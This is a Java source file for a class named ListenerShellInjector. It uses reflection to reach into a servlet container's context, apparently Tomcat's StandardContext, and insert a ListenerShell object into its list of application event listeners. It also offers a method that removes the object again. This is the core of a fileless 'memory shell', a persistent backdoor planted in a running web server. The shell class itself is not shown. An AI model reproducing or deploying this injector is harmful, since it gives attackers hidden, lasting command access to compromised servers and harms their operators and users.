package org.sample.listener;

import org.sample.utils.Reflections;

import java.util.List;

public class ListenerShellInjector {

    private final Object standardContext;

    public ListenerShellInjector(Object standardContext) {
        this.standardContext = standardContext;
    }

    @SuppressWarnings("unchecked")
    public boolean inject() throws Exception {
        List<Object> listeners = null;
        Object[] listenersArray = null;
        String fieldName = null;

        for (String name : new String[]{
                "applicationEventListenersList",
                "applicationEventListenersObjects",
                "applicationEventListeners"
        }) {
            try {
                Object obj = Reflections.getField(standardContext, name);
                if (obj instanceof List) {
                    listeners = (List<Object>) obj;
                    fieldName = name;
                    break;
                } else if (obj instanceof Object[]) {
                    listenersArray = (Object[]) obj;
                    fieldName = name;
                    break;
                }
            } catch (Exception ignored) {}
        }

        if (listeners == null && listenersArray == null) {
            listeners = new java.util.ArrayList<>();
            Reflections.setField(standardContext, "applicationEventListenersList", listeners);
            fieldName = "applicationEventListenersList";
        }

        if (listeners != null) {
            for (Object l : listeners) {
                if (l instanceof ListenerShell) return false;
            }
        }
        if (listenersArray != null) {
            for (Object l : listenersArray) {
                if (l instanceof ListenerShell) return false;
            }
        }

        ListenerShell shellListener = new ListenerShell();

        if (listeners != null) {
            listeners.add(shellListener);
        } else {
            Object[] newArray = new Object[listenersArray.length + 1];
            System.arraycopy(listenersArray, 0, newArray, 0, listenersArray.length);
            newArray[listenersArray.length] = shellListener;
            Reflections.setField(standardContext, fieldName, newArray);
        }

        return true;
    }

    @SuppressWarnings("unchecked")
    public void remove() throws Exception {
        for (String name : new String[]{
                "applicationEventListenersList",
                "applicationEventListenersObjects"
        }) {
            try {
                Object obj = Reflections.getField(standardContext, name);
                if (obj instanceof List) {
                    ((List<Object>) obj).removeIf(l -> l instanceof ListenerShell);
                    return;
                }
            } catch (Exception ignored) {}
        }
    }
}
